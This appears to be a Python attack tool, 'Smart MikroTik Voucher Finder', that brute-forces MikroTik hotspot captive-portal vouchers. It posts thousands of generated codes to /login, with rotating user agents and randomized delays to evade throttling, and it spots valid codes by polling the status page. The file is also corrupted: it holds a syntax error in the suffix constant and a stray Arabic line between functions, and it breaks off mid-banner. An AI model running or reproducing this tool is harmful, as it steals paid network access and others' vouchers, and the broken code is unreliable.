#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
╔══════════════════════════════════════════════════════════════╗
║  Smart MikroTik Voucher Finder — V15                          ║
║  • English Interface                                          ║
║  • HOK Skull Banner                                           ║
║  • Auto gateway detection (ip route + /proc/net/route)        ║
║  • Hotspot page discovery + redirect handling                 ║
║  • Network monitoring / change / disconnect alerts            ║
║  • User session + Cookies monitoring                          ║
║  • Last 5 verified vouchers (SQLite)                          ║
║  • Response time + adaptive delay + Semaphore                 ║
║  • uptime-reset success detection (V14 core preserved)        ║
╚══════════════════════════════════════════════════════════════╝
"""

import os, re, sys, json, time, random, asyncio, sqlite3, contextlib
import socket, struct, subprocess
from urllib.parse import urljoin, urlparse
from datetime import datetime


def _install(pkg):
    try:
        __import__(pkg)
    except ImportError:
        print(f"[*] Installing: {pkg} ...")
        os.system(f"{sys.executable} -m pip install {pkg}")


for _p in ("aiohttp", "bs4", "colorama"):
    _install(_p)

import aiohttp
from bs4 import BeautifulSoup
from colorama import Fore, Style, init
init(autoreset=True)


# ==================== CONFIG ====================
STATUS_PATH          = "/status?var=callBack"
DEFAULT_TARGET       = "http://7.7.7.7"
DEFAULT_PREFIX       = "530495"
DEFAULT_SUFFIX       = ""45
DEFAULT_VAR_DIGITS   = 5
DEFAULT_MAX_ATTEMPTS = 100000

MAX_CONCURRENT     = 15
REQUEST_TIMEOUT    = 4
STATUS_TIMEOUT     = 3
RETRY_ATTEMPTS     = 2
RETRY_DELAY        = 0.8
DELAY_MIN          = 0.5
DELAY_MAX          = 1.2
BATCH_SIZE         = 50
BATCH_REST         = 5
RAPID_CHECKS       = [0.0, 0.05, 0.1, 0.2, 0.35, 0.6, 1.0, 1.5, 2.2]
FRESH_UPTIME_SECONDS = 15
DEBUG_FIRST_N      = 2

NET_CHECK_INTERVAL = 20
CONNECTIVITY_URLS  = [
    "http://connectivitycheck.gstatic.com/generate_204",
    "http://captive.apple.com/hotspot-detect.html",
]
SLOW_RESPONSE_MS   = 2000
VERY_SLOW_MS       = 5000

USER_AGENTS = [
    "Mozilla/5.0 (Linux; Android 10; SM-G973F) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Mobile Safari/537.36",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 16_0 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/16.0 Mobile/15E148 Safari/604.1",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/119.0.0.0 Safari/537.36",
]


# ==================== HELPERS ====================
def is_logged_in(value):
    if isinstance(value, bool):
        return value
    return str(value).strip().lower() in ("yes", "true", "1", "on")


def status_is_active(st):
    if not st or not isinstance(st, dict):
        return False
    if not is_logged_in(st.get("logged_in")):
        return False
    ip = str(st.get("ip", "")).strip()
    uptime = str(st.get("uptime", "")).strip()
    user = get_status_username(st) or ""
    if user and user not in ("-", "N/A"):
        return True
    if ip and ip != "-" and uptime and uptime not in ("-", ""):
        return True
    return False


def get_status_username(st):
    if not st or not isinstance(st, dict):
        return None
    for key in ("username", "Username", "name", "Name", "user", "login",
                "user_name", "user-name", "usr"):
        v = st.get(key)
        if v is not None:
            v = str(v).strip()
            if v and v not in ("-", "N/A", "---", ""):
                return v
    return None


def parse_uptime_seconds(s):
    if not s:
        return -1
    m = re.match(r'(?:(\d+)d)?(?:(\d+)h)?(?:(\d+)m)?(?:(\d+)s)?$', str(s).strip())
    if not m:
        return -1
    d = int(m.group(1) or 0)
    h = int(m.group(2) or 0)
    mi = int(m.group(3) or 0)
    sec = int(m.group(4) or 0)
    return d * 86400 + h * 3600 + mi * 60 + sec
الكود-الصحيح

def human_bytes(n):
    try:
        v = float(n)
    except (TypeError, ValueError):
        return "0 B"
    units = ["B", "KB", "MB", "GB", "TB"]
    i = 0
    while v >= 1024 and i < len(units) - 1:
        v /= 1024.0
        i += 1
    return f"{v:.2f} {units[i]}"


def safe_json(text):
    if not text:
        return None
    try:
        return json.loads(text)
    except Exception:
        pass
    s, e = text.find("{"), text.rfind("}")
    if s != -1 and e > s:
        try:
            return json.loads(text[s:e + 1])
        except Exception:
            return None
    return None


def clean_url(raw):
    raw = raw.strip()
    if not raw:
        return DEFAULT_TARGET
    if not raw.lower().startswith(("http://", "https://")):
        raw = "http://" + raw
    raw = re.sub(r"/ilogin", "/login", raw, flags=re.IGNORECASE)
    raw = raw.split("#")[0].split("?")[0]
    return raw


def sanitize_name(name):
    name = name.strip()
    if not name:
        return ""
    name = re.sub(r"[^A-Za-z0-9._-]", "_", name)
    name = re.sub(r"[._-]{2,}", "_", name)
    return name.strip("._-") or ""


def looks_like_username(s):
    if not s:
        return False
    s = str(s).strip()
    if len(s) < 2 or len(s) > 64:
        return False
    if re.fullmatch(r'[A-Fa-f0-9]{20,}', s):
        return False
    if s.endswith("==") or (s.endswith("=") and len(s) > 20):
        return False
    return True


# ==================== NETWORK DETECTION ====================
def _hex_to_ip(h):
    try:
        return socket.inet_ntoa(struct.pack("<L", int(h, 16)))
    except Exception:
        return None


def parse_proc_net_route():
    routes = []
    try:
        with open("/proc/net/route", "r") as f:
            lines = f.read().strip().split("\n")[1:]
        for line in lines:
            parts = line.split()
            if len(parts) < 4:
                continue
            iface = parts[0]
            dest = _hex_to_ip(parts[1])
            gw = _hex_to_ip(parts[2])
            try:
                flags = int(parts[3], 16)
            except Exception:
                flags = 0
            if dest is None or gw is None:
                continue
            routes.append((iface, dest, gw, flags))
    except Exception:
        pass
    return routes


def detect_gateway():
    for iface, dest, gw, flags in parse_proc_net_route():
        if not (flags & 0x0001):
            continue
        if not (flags & 0x0002):
            continue
        if dest == "0.0.0.0" and gw != "0.0.0.0":
            return gw, iface

    try:
        out = subprocess.check_output(
            ["ip", "route", "show", "default"],
            timeout=2, stderr=subprocess.DEVNULL
        ).decode("utf-8", "ignore")
        m = re.search(r"default\s+via\s+(\d+\.\d+\.\d+\.\d+)\s+dev\s+(\S+)", out)
        if m:
            return m.group(1), m.group(2)
    except Exception:
        pass

    try:
        out = subprocess.check_output(
            ["ip", "route"], timeout=2, stderr=subprocess.DEVNULL
        ).decode("utf-8", "ignore")
        m = re.search(r"default\s+via\s+(\d+\.\d+\.\d+\.\d+)\s+dev\s+(\S+)", out)
        if m:
            return m.group(1), m.group(2)
    except Exception:
        pass

    return None, None


def detect_active_interfaces():
    ifaces = []
    try:
        with open("/proc/net/dev", "r") as f:
            for line in f.readlines()[2:]:
                if ":" in line:
                    name = line.split(":")[0].strip()
                    if name and name != "lo":
                        ifaces.append(name)
    except Exception:
        pass
    return ifaces


def detect_hotspot_url_sync(gateway, user_url=None, timeout=4):
    try:
        import urllib.request, urllib.error
    except Exception:
        return None

    candidates = []
    if user_url:
        candidates.append(user_url.rstrip("/") + "/")
    if gateway:
        candidates.append(f"http://{gateway}/")
    candidates += CONNECTIVITY_URLS

    for url in candidates:
        try:
            req = urllib.request.Request(url, headers={"User-Agent": USER_AGENTS[0]})
            with urllib.request.urlopen(req, timeout=timeout) as resp:
                final = resp.geturl()
                if final and final != url and any(
                    kw in final.lower() for kw in ("hotspot", "login", "auth", "captive")
                ):
                    return final
                if url.startswith(f"http://{gateway}") and resp.status == 200:
                    return url
        except urllib.error.HTTPError as e:
            if e.code in (301, 302, 303, 307, 308):
                loc = e.headers.get("Location")
                if loc:
                    return urljoin(url, loc)
        except Exception:
            continue
    return None


# ==================== USERNAME EXTRACTION ====================
def extract_username_from_cookies(cookie_jar):
    try:
        for cookie in cookie_jar:
            kl = cookie.key.lower()
            if any(k in kl for k in ("username", "user_name", "user-name",
                                     "login", "usr", "hotspot_user")):
                v = str(cookie.value or "").strip()
                if v and looks_like_username(v):
                    return v
    except Exception:
        pass
    return None


def extract_username_from_html(html):
    if not html:
        return None
    try:
        soup = BeautifulSoup(html, "html.parser")
        for field in ("username", "user", "name", "login"):
            inp = soup.find("input", {"name": field})
            if inp and inp.get("value"):
                v = str(inp["value"]).strip()
                if looks_like_username(v):
                    return v
        for pat in (r'"username"\s*:\s*"([^"]+)"',
                    r'"user"\s*:\s*"([^"]+)"',
                    r'"login"\s*:\s*"([^"]+)"'):
            m = re.search(pat, html)
            if m and looks_like_username(m.group(1)):
                return m.group(1)
    except Exception:
        pass
    return None


# ==================== DATABASE ====================
class Database:
    def __init__(self, path):
        self.conn = sqlite3.connect(path)
        self.conn.execute("""
            CREATE TABLE IF NOT EXISTS attempted (
                number TEXT PRIMARY KEY,
                timestamp DATETIME DEFAULT CURRENT_TIMESTAMP
            )
        """)
        self.conn.execute("""
            CREATE TABLE IF NOT EXISTS verified (
                id INTEGER PRIMARY KEY AUTOINCREMENT,
                voucher TEXT NOT NULL,
                username TEXT,
                network TEXT,
                session_status TEXT,
                timestamp DATETIME DEFAULT CURRENT_TIMESTAMP
            )
        """)
        self.conn.commit()
        self._cache = set()
        for row in self.conn.execute("SELECT number FROM attempted"):
            self._cache.add(row[0])

    def add(self, v):
        if v in self._cache:
            return
        self._cache.add(v)
        with contextlib.suppress(Exception):
            self.conn.execute("INSERT OR IGNORE INTO attempted(number) VALUES (?)", (v,))
            self.conn.commit()

    def exists(self, v):
        return v in self._cache

    def count(self):
        return len(self._cache)

    def add_verified(self, voucher, username="", network="", session_status=""):
        with contextlib.suppress(Exception):
            self.conn.execute(
                "INSERT INTO verified(voucher, username, network, session_status) "
                "VALUES (?, ?, ?, ?)",
                (voucher, username or "", network or "", session_status or "")
            )
            self.conn.commit()

    def last_verified(self, n=5):
        try:
            cur = self.conn.execute(
                "SELECT voucher, username, network, session_status, timestamp "
                "FROM verified ORDER BY id DESC LIMIT ?", (n,)
            )
            return cur.fetchall()
        except sqlite3.OperationalError:
            return []

    def close(self):
        with contextlib.suppress(Exception):
            self.conn.close()


# ==================== NETWORK MONITOR ====================
class NetworkState:
    def __init__(self):
        self.gateway = None
        self.iface = None
        self.hotspot_url = None
        self.online = False
        self.last_check = 0.0
        self.rtt_ms = 0.0

    def signature(self):
        return (self.gateway, self.iface)


class NetworkMonitor:
    def __init__(self, finder):
        self.finder = finder
        self.state = NetworkState()
        self.stop = False
        self.prev_online = None

    async def _probe_connectivity(self, session):
        for url in CONNECTIVITY_URLS:
            t0 = time.time()
            try:
                async with session.get(
                    url, timeout=aiohttp.ClientTimeout(total=5),
                    allow_redirects=True, ssl=False
                ) as resp:
                    rtt = (time.time() - t0) * 1000
                    body = await resp.text()
                    if resp.status in (200, 204):
                        if "generate_204" in url and resp.status == 204:
                            return True, rtt
                        if "captive.apple.com" in url and "Success" in body:
                            return True, rtt
            except Exception:
                continue
        return False, 0.0

    async def update(self):
        gw, iface = detect_gateway()
        self.state.gateway = gw
        self.state.iface = iface
        self.state.last_check = time.time()

        online = False
        rtt = 0.0
        try:
            async with aiohttp.ClientSession(
                timeout=aiohttp.ClientTimeout(total=6)
            ) as s:
                online, rtt = await self._probe_connectivity(s)
        except Exception:
            pass
        self.state.online = online
        self.state.rtt_ms = rtt

        if not online and gw and not self.state.hotspot_url:
            url = detect_hotspot_url_sync(gw, user_url=self.finder.raw_url)
            if url:
                self.state.hotspot_url = url

    async def run(self):
        try:
            await self.update()
        except Exception:
            pass

        while not self.stop:
            try:
                old_sig = self.state.signature()
                old_online = self.state.online
                await self.update()
                new_sig = self.state.signature()

                if (old_sig[0] and new_sig[0] and old_sig != new_sig):
                    print(f"\n{Fore.RED}{'═' * 62}")
                    print(f"{Fore.RED}[!] NETWORK CHANGED!")
                    print(f"{Fore.RED}    Old: {old_sig}")
                    print(f"{Fore.RED}    New: {new_sig}")
                    print(f"{Fore.RED}{'═' * 62}\n")
                    await self.finder.on_network_change(old_sig, new_sig)

                if old_online is True and not self.state.online:
                    print(f"\n{Fore.YELLOW}[!] Internet connection LOST\n")
                elif old_online is False and self.state.online:
                    print(f"\n{Fore.GREEN}[+] Internet connection RESTORED\n")

                self.prev_online = self.state.online
            except asyncio.CancelledError:
                break
            except Exception:
                pass

            try:
                await asyncio.sleep(NET_CHECK_INTERVAL)
            except asyncio.CancelledError:
                break


# ==================== FINDER ====================
class Finder:
    def __init__(self, start_url, network_name, prefix, suffix, var_digits, max_attempts):
        self.raw_url = clean_url(start_url).rstrip("/")
        parsed = urlparse(self.raw_url)
        self.router_host = parsed.hostname or "t.net"
        self.scheme = parsed.scheme or "http"
        self.base = f"{self.scheme}://{self.router_host}"

        if network_name:
            slug = sanitize_name(network_name)
        else:
            slug = sanitize_name(self.router_host) or "default"
        self.network_slug = slug
        self.db_file = f"history_{slug}.db"
        self.output_file = f"valid_{slug}.txt"

        self.prefix = prefix
        self.suffix = suffix
        self.var_digits = var_digits
        self.max_attempts = max_attempts

        self.db = Database(self.db_file)
        self.login_url = f"{self.base}/login"
        self.form_data_template = {}
        self.session = None

        self.total_attempts = self.db.count()
        self.error_count = 0
        self.start_time = None
        self.stop_event = asyncio.Event()
        self.found_voucher = None
        self.current_voucher = None
        self.last_status = {}
        self.status_lock = asyncio.Lock()
        self.semaphore = asyncio.Semaphore(MAX_CONCURRENT)
        self.debug_count = 0
        self.since_rest = 0
        self.last_response_time_ms = 0.0

        self.network_monitor = NetworkMonitor(self)
        self.last_session_info = {}
        self.network_changed_flag = False

        self.queue = asyncio.Queue(maxsize=MAX_CONCURRENT * 5)
        self.workers = []

    async def init_session(self):
        connector = aiohttp.TCPConnector(
            limit=MAX_CONCURRENT * 2,
            limit_per_host=MAX_CONCURRENT * 2,
            ttl_dns_cache=300, ssl=False,
        )
        cookie_jar = aiohttp.CookieJar(unsafe=True)
        self.session = aiohttp.ClientSession(
            connector=connector,
            timeout=aiohttp.ClientTimeout(total=REQUEST_TIMEOUT),
            cookie_jar=cookie_jar,
        )

    async def close_session(self):
        if self.session:
            with contextlib.suppress(Exception):
                await self.session.close()
        self.db.close()

    def _ua(self):
        return random.choice(USER_AGENTS)

    def _compute_delay(self):
        base = random.uniform(DELAY_MIN, DELAY_MAX)
        if self.last_response_time_ms > VERY_SLOW_MS:
            base *= 4.0
        elif self.last_response_time_ms > SLOW_RESPONSE_MS:
            base *= 2.0
        return min(base, 6.0)

    async def _get_with_retry(self, url, **kwargs):
        last_exc = None
        for attempt in range(RETRY_ATTEMPTS):
            try:
                kwargs["headers"] = {"User-Agent": self._ua(), **kwargs.get("headers", {})}
                t0 = time.time()
                async with self.session.get(url, ssl=False, **kwargs) as resp:
                    text = await resp.text()
                    self.last_response_time_ms = (time.time() - t0) * 1000
                    return resp, text
            except Exception as e:
                last_exc = e
                self.error_count += 1
                if attempt < RETRY_ATTEMPTS - 1:
                    await asyncio.sleep(RETRY_DELAY)
        raise last_exc if last_exc else RuntimeError("unknown")

    async def _post_with_retry(self, url, **kwargs):
        last_exc = None
        for attempt in range(RETRY_ATTEMPTS):
            try:
                kwargs["headers"] = {"User-Agent": self._ua(), **kwargs.get("headers", {})}
                t0 = time.time()
                async with self.session.post(url, ssl=False, **kwargs) as resp:
                    code = resp.status
                    location = resp.headers.get("Location", "")
                    body = await resp.text()
                    self.last_response_time_ms = (time.time() - t0) * 1000
                    return code, location, body
            except Exception as e:
                last_exc = e
                self.error_count += 1
                if attempt < RETRY_ATTEMPTS - 1:
                    await asyncio.sleep(RETRY_DELAY)
        raise last_exc if last_exc else RuntimeError("unknown")

    async def get_status_raw(self):
        url = f"{self.base}{STATUS_PATH}"
        try:
            resp, text = await self._get_with_retry(
                url,
                timeout=aiohttp.ClientTimeout(total=STATUS_TIMEOUT),
                allow_redirects=False,
                headers={
                    "Accept": "application/json, text/plain, */*",
                    "X-Requested-With": "XMLHttpRequest",
                    "Cache-Control": "no-cache",
                },
            )
            return safe_json(text), text
        except Exception as e:
            return None, f"EXC: {e}"

    async def get_status(self):
        data, _ = await self.get_status_raw()
        return data

    async def read_session_info(self):
        status = await self.get_status()
        cookies_user = None
        try:
            cookies_user = extract_username_from_cookies(self.session.cookie_jar)
        except Exception:
            pass
        status_user = get_status_username(status) if status else None
        html_user = None
        if not (status_user or cookies_user):
            _, text = await self.get_status_raw()
            if text and not text.startswith("EXC"):
                html_user = extract_username_from_html(text)
        username = status_user or cookies_user or html_user
        info = {
            "active": status_is_active(status) if status else False,
            "username": username,
            "ip": (status or {}).get("ip", "-"),
            "uptime": (status or {}).get("uptime", "-"),
            "left": (status or {}).get("session_time_left", "-"),
        }
        self.last_session_info = info
        return info

    def _save_result(self, voucher, status):
        line = (
            f"[{datetime.now()}] Voucher: {voucher} | "
            f"IP: {status.get('ip','-')} | "
            f"Uptime: {status.get('uptime','-')} | "
            f"Left: {status.get('session_time_left','-')} | "
            f"RX: {human_bytes(status.get('bytes_in',0))} | "
            f"TX: {human_bytes(status.get('bytes_out',0))}\n"
        )
        with open(self.output_file, "a", encoding="utf-8") as f:
            f.write(line)

    def _save_verified(self, voucher, status=None):
        username = get_status_username(status) if status else None
        sess_status = "active" if (status and status_is_active(status)) else "unknown"
        self.db.add_verified(voucher, username or "", self.network_slug, sess_status)

    def _print_last_verified(self):
        rows = self.db.last_verified(5)
        print(f"{Fore.CYAN}{'─' * 62}")
        print(f"{Fore.CYAN}  [*] Last 5 verified vouchers:")
        if not rows:
            print(f"{Fore.YELLOW}      (no verified vouchers yet)")
        else:
            for v, u, n, s, t in rows:
                print(f"{Fore.CYAN}      - {v:18s} | user={str(u or '-'):14s} | "
                      f"net={str(n or '-'):10s} | {str(t)[:19]} | {s or '-'}")
        print(f"{Fore.CYAN}{'─' * 62}")

    def _print_found(self, voucher, status):
        print(f"\n{Fore.GREEN}{Style.BRIGHT}{'═' * 62}")
        print(f"{Fore.GREEN}{Style.BRIGHT}   [+] VALID VOUCHER FOUND!")
        print(f"{Fore.GREEN}{Style.BRIGHT}{'═' * 62}")
        print(f"{Fore.GREEN}   Voucher      : {Style.BRIGHT}{voucher}")
        print(f"{Fore.GREEN}   IP           : {status.get('ip','-')}")
        print(f"{Fore.GREEN}   Username     : {get_status_username(status) or '-'}")
        print(f"{Fore.GREEN}   Uptime       : {status.get('uptime','-')}")
        print(f"{Fore.GREEN}   Time left    : {status.get('session_time_left','-')}")
        print(f"{Fore.GREEN}   RX (used)    : {human_bytes(status.get('bytes_in',0))}")
        print(f"{Fore.GREEN}   TX (sent)    : {human_bytes(status.get('bytes_out',0))}")
        print(f"{Fore.GREEN}   Balance      : {human_bytes(status.get('remain_bytes_total',0))}")
        print(f"{Fore.GREEN}{Style.BRIGHT}{'═' * 62}")
        print(f"{Fore.YELLOW}   Saved to: {self.output_file}")

    async def extract_form(self):
        candidates = [self.raw_url, f"{self.base}/", f"{self.base}/index.html",
                      f"{self.base}/login.html", f"{self.base}/login"]

        print(f"{Fore.YELLOW}[*] Searching for login form...")
        found = None
        for url in candidates:
            try:
                resp, html = await self._get_with_retry(url, allow_redirects=True)
                if resp.status != 200:
                    continue
                final = str(resp.url)
                soup = BeautifulSoup(html, "html.parser")
                form = soup.find("form")
                if form:
                    print(f"    {Fore.GREEN}OK{Fore.RESET} {url} -> {final}")
                    found = (final, form)
                    break
            except Exception:
                pass

        if not found:
            print(f"{Fore.RED}[-] Login form not found.")
            return False

        final_url, form = found
        for inp in form.find_all("input"):
            if inp.get("name"):
                self.form_data_template[inp["name"]] = inp.get("value", "")

        self.form_data_template.setdefault("username", "")
        self.form_data_template.setdefault("password", "")
        self.form_data_template.setdefault("popup", "true")
        self.form_data_template["dst"] = self.base + "/"

        print(f"{Fore.GREEN}[+] Form fields : {list(self.form_data_template.keys())}")
        print(f"{Fore.GREEN}[+] POST URL    : {self.login_url}")
        print(f"{Fore.CYAN}[*] Network name: {self.network_slug}")
        print(f"{Fore.CYAN}[*] Database    : {self.db_file}  ({self.db.count()} entries)")
        print(f"{Fore.CYAN}[*] Output file : {self.output_file}")
        return True

    def generate_voucher(self):
        max_val = 10 ** self.var_digits - 1
        if self.db.count() >= (max_val + 1):
            return None
        for _ in range(50):
            num = random.randint(0, max_val)
            v = f"{self.prefix}{str(num).zfill(self.var_digits)}{self.suffix}"
            if not self.db.exists(v):
                self.db.add(v)
                return v
        for num in range(max_val + 1):
            v = f"{self.prefix}{str(num).zfill(self.var_digits)}{self.suffix}"
            if not self.db.exists(v):
                self.db.add(v)
                return v
        return None

    async def producer(self):
        sent = 0
        while sent < self.max_attempts and not self.stop_event.is_set():
            v = self.generate_voucher()
            if v is None:
                break
            await self.queue.put(v)
            sent += 1
        await self.queue.put(None)

    async def try_login(self, voucher, debug=False):
        async with self.status_lock:
            before = await self.get_status()
        before_active = status_is_active(before)
        before_uptime_str = str(before.get("uptime", "")).strip() if before else ""
        before_uptime = parse_uptime_seconds(before_uptime_str)

        try:
            try:
                from yarl import URL as _URL
                cookie_url = _URL(self.base + "/")
            except Exception:
                cookie_url = self.base + "/"
            self.session.cookie_jar.update_cookies(
                {"username": voucher, "password": ""},
                response_url=cookie_url
            )
        except Exception:
            pass

        data = self.form_data_template.copy()
        data["username"] = voucher
        data["password"] = ""
        data["dst"] = self.base + "/"

        code1, loc1 = 0, ""
        try:
            code1, loc1, _ = await self._post_with_retry(
                self.login_url, data=data, allow_redirects=False,
                headers={
                    "Content-Type": "application/x-www-form-urlencoded",
                    "Referer": self.raw_url,
                    "Origin": self.base,
                },
            )
        except Exception as e:
            if debug:
                print(f"      POST failed: {str(e)[:60]}")

        if debug:
            print(f"      POST /login -> {code1} | Loc={loc1 or '-'}")

        for i, wait in enumerate(RAPID_CHECKS):
            if i > 0:
                await asyncio.sleep(wait - RAPID_CHECKS[i - 1])
            async with self.status_lock:
                st = await self.get_status()
            if not st:
                continue

            u = get_status_username(st)
            now_active = status_is_active(st)
            now_uptime_str = str(st.get("uptime", "")).strip()
            now_uptime = parse_uptime_seconds(now_uptime_str)

            if debug:
                print(f"      [P#{i+1} @{wait}s] user='{u or '-'}' "
                      f"uptime='{now_uptime_str}' active={now_active}")

            if u and u == voucher:
                return True, st

            if now_active:
                if before_uptime > 30 and 0 <= now_uptime <= FRESH_UPTIME_SECONDS:
                    if debug:
                        print(f"      >> uptime reset: {before_uptime_str} -> {now_uptime_str}")
                    return True, st
                if not before_active and now_uptime >= 0 and now_uptime <= FRESH_UPTIME_SECONDS:
                    return True, st

            if now_active and not before_active:
                return True, st

        try:
            get_url = f"{self.base}/login?username={voucher}&password=&dst={self.base}/"
            resp, _ = await self._get_with_retry(
                get_url, allow_redirects=False,
                headers={"Referer": self.raw_url},
            )
            if debug:
                print(f"      GET /login -> {resp.status}")
        except Exception:
            pass

        await asyncio.sleep(0.4)
        async with self.status_lock:
            st = await self.get_status()
        if st and status_is_active(st):
            u = get_status_username(st)
            if u and u == voucher:
                return True, st
            now_uptime = parse_uptime_seconds(str(st.get("uptime", "")))
            if before_uptime > 30 and 0 <= now_uptime <= FRESH_UPTIME_SECONDS:
                return True, st
            if not before_active and 0 <= now_uptime <= FRESH_UPTIME_SECONDS:
                return True, st

        return False, None

    async def on_network_change(self, old_sig, new_sig):
        self.network_changed_flag = True
        self.stop_event.set()
        with contextlib.suppress(Exception):
            await self.close_session()
            await self.init_session()

    async def worker(self, wid):
        with contextlib.suppress(Exception):
            await self._get_with_retry(self.raw_url)

        while not self.stop_event.is_set():
            try:
                voucher = await asyncio.wait_for(self.queue.get(), timeout=0.5)
            except asyncio.TimeoutError:
                continue

            if voucher is None:
                self.queue.task_done()
                break

            self.current_voucher = voucher
            self.debug_count += 1
            is_debug = self.debug_count <= DEBUG_FIRST_N

            await asyncio.sleep(self._compute_delay())

            async with self.semaphore:
                async with self.status_lock:
                    self.since_rest += 1
                    need_rest = self.since_rest >= BATCH_SIZE
                    if need_rest:
                        self.since_rest = 0

                if need_rest:
                    print(f"\n{Fore.YELLOW}[zzz] Resting {BATCH_REST}s after {BATCH_SIZE} attempts...")
                    await asyncio.sleep(BATCH_REST)

                self.total_attempts += 1

                if is_debug:
                    print(f"\n{Fore.CYAN}--- Attempt #{self.debug_count} : {voucher} ---")

                success, status = await self.try_login(voucher, debug=is_debug)

            if success:
                self.found_voucher = voucher
                if isinstance(status, dict):
                    self.last_status = status
                self._save_result(voucher, self.last_status or {})
                self._save_verified(voucher, self.last_status or {})
                self._print_found(voucher, self.last_status or {})
                self.stop_event.set()
                while not self.queue.empty():
                    with contextlib.suppress(Exception):
                        self.queue.get_nowait()
                        self.queue.task_done()
                self.queue.task_done()
                return

            self.queue.task_done()

    async def ui_reporter(self):
        while not self.stop_event.is_set():
            elapsed = time.time() - self.start_time if self.start_time else 0
            rate = self.total_attempts / elapsed if elapsed > 0 else 0
            ns = self.network_monitor.state
            online = "+" if ns.online else "x"
            sys.stdout.write(
                f"\r{Fore.CYAN}[att {self.total_attempts}/{self.max_attempts}] "
                f"[{rate:5.1f}/s] [err {self.error_count}] "
                f"[{self.last_response_time_ms:4.0f}ms] "
                f"[net {online} {ns.gateway or '-'}] "
                f"[voucher {self.current_voucher or '---'}]\033[K"
            )
            sys.stdout.flush()
            await asyncio.sleep(0.4)
        sys.stdout.write("\r" + " " * 130 + "\r")
        sys.stdout.flush()

    async def shutdown(self):
        self.stop_event.set()
        self.network_monitor.stop = True
        for t in self.workers:
            if not t.done():
                t.cancel()
        with contextlib.suppress(asyncio.CancelledError):
            await asyncio.gather(*self.workers, return_exceptions=True)
        await self.close_session()

    def _print_network_info(self):
        ns = self.network_monitor.state
        print(f"{Fore.YELLOW}{'─' * 62}")
        print(f"{Fore.CYAN}[NET] Current network:")
        print(f"{Fore.CYAN}      Gateway      : {ns.gateway or 'unknown'}")
        print(f"{Fore.CYAN}      Interface    : {ns.iface or '-'}")
        print(f"{Fore.CYAN}      Hotspot URL  : {ns.hotspot_url or 'not detected yet'}")
        print(f"{Fore.CYAN}      Connection   : {'ONLINE' if ns.online else 'OFFLINE'}")
        print(f"{Fore.CYAN}      Response time: {ns.rtt_ms:.0f} ms")
        print(f"{Fore.CYAN}      Target URL   : {self.raw_url}")
        print(f"{Fore.YELLOW}{'─' * 62}")

    async def _async_input(self, prompt=""):
        try:
            loop = asyncio.get_running_loop()
            return await loop.run_in_executor(None, lambda: input(prompt))
        except (EOFError, KeyboardInterrupt):
            return ""

    async def run(self):
        print(f"{Fore.YELLOW}[*] Detecting network...")
        gw, iface = detect_gateway()
        if gw:
            print(f"{Fore.GREEN}    OK Gateway: {gw} ({iface})")
        else:
            print(f"{Fore.YELLOW}    i  Gateway not detected automatically")

        self._print_last_verified()

        await self.init_session()

        monitor_task = asyncio.create_task(self.network_monitor.run())
        await asyncio.sleep(0.5)
        self._print_network_info()

        print(f"{Fore.YELLOW}[*] URL      : {self.raw_url}")
        print(f"{Fore.YELLOW}[*] Router   : {self.router_host}")
        print(f"{Fore.YELLOW}[*] Network  : {self.network_slug}")
        print(f"{Fore.YELLOW}[*] Status   : {self.base}{STATUS_PATH}")
        print(f"{Fore.YELLOW}[*] Workers  : {MAX_CONCURRENT}\n")

        print(f"{Fore.CYAN}[Check] Reading status before start...")
        init_status, _ = await self.get_status_raw()

        if init_status and isinstance(init_status, dict):
            li = str(init_status.get("logged_in", "")).lower()
            ip = str(init_status.get("ip", "")).strip()
            uptime = str(init_status.get("uptime", "")).strip()
            uname = get_status_username(init_status)

            print(f"{Fore.GREEN}      OK status endpoint working")
            print(f"{Fore.YELLOW}      logged_in={li}  ip='{ip or '-'}'  uptime='{uptime or '-'}'")

            if status_is_active(init_status):
                if uname:
                    print(f"\n{Fore.GREEN}{Style.BRIGHT}[!] Registered voucher found: {uname}")
                    self._save_result(uname, init_status)
                    self._save_verified(uname, init_status)
                    ans = await self._async_input(
                        f"\n{Fore.CYAN}Search for another voucher? (y/N): {Fore.RESET}"
                    )
                    if ans.strip().lower() != "y":
                        self.network_monitor.stop = True
                        if not monitor_task.done():
                            monitor_task.cancel()
                        with contextlib.suppress(asyncio.CancelledError):
                            await monitor_task
                        await self.close_session()
                        return
                else:
                    print(f"\n{Fore.YELLOW}[!] Active session exists but router hides voucher name.")
                    print(f"{Fore.YELLOW}[i] Please log out from the browser first.")
                    print(f"{Fore.CYAN}[i] Then press Enter to start guessing...")
                    await self._async_input()
                    await asyncio.sleep(2)
                    chk, _ = await self.get_status_raw()
                    if status_is_active(chk):
                        print(f"{Fore.RED}[!] Session still active - attempts may fail.")
        else:
            print(f"{Fore.YELLOW}      i No active voucher currently")

        if not await self.extract_form():
            print(f"{Fore.RED}[-] Failed to extract login form.")
            self.network_monitor.stop = True
            if not monitor_task.done():
                monitor_task.cancel()
            with contextlib.suppress(asyncio.CancelledError):
                await monitor_task
            await self.close_session()
            return

        print(f"\n{Fore.GREEN}[+] Starting guess (max: {self.max_attempts})\n")
        self.start_time = time.time()

        producer_task = asyncio.create_task(self.producer())
        ui_task = asyncio.create_task(self.ui_reporter())
        self.workers = [asyncio.create_task(self.worker(i)) for i in range(MAX_CONCURRENT)]

        try:
            await self.stop_event.wait()
        except KeyboardInterrupt:
            print(f"\n{Fore.CYAN}[*] Manual stop.")
        finally:
            self.network_monitor.stop = True
            if not monitor_task.done():
                monitor_task.cancel()
            with contextlib.suppress(asyncio.CancelledError):
                await monitor_task
            await self.shutdown()
            for t in [producer_task, ui_task] + self.workers:
                if not t.done():
                    t.cancel()
            with contextlib.suppress(asyncio.CancelledError):
                await asyncio.gather(producer_task, ui_task, *self.workers,
                                     return_exceptions=True)

        print()
        if self.network_changed_flag:
            print(f"{Fore.RED}[!] Search stopped due to network change. Restart required.")
        elif self.found_voucher:
            self._print_found(self.found_voucher, self.last_status or {})
        else:
            print(f"{Fore.YELLOW}[!] Stopped without result. Attempts: {self.total_attempts}")


# ==================== BANNER ====================
def print_banner():
    skull = r'''
       .ed"""""""""""$$$$be.
     -"           ^""$$$$$e.
    /              $$$$$$$$b
   d              $$$$$$$$$$b
   '            .e$$$$$$$$$$$$$
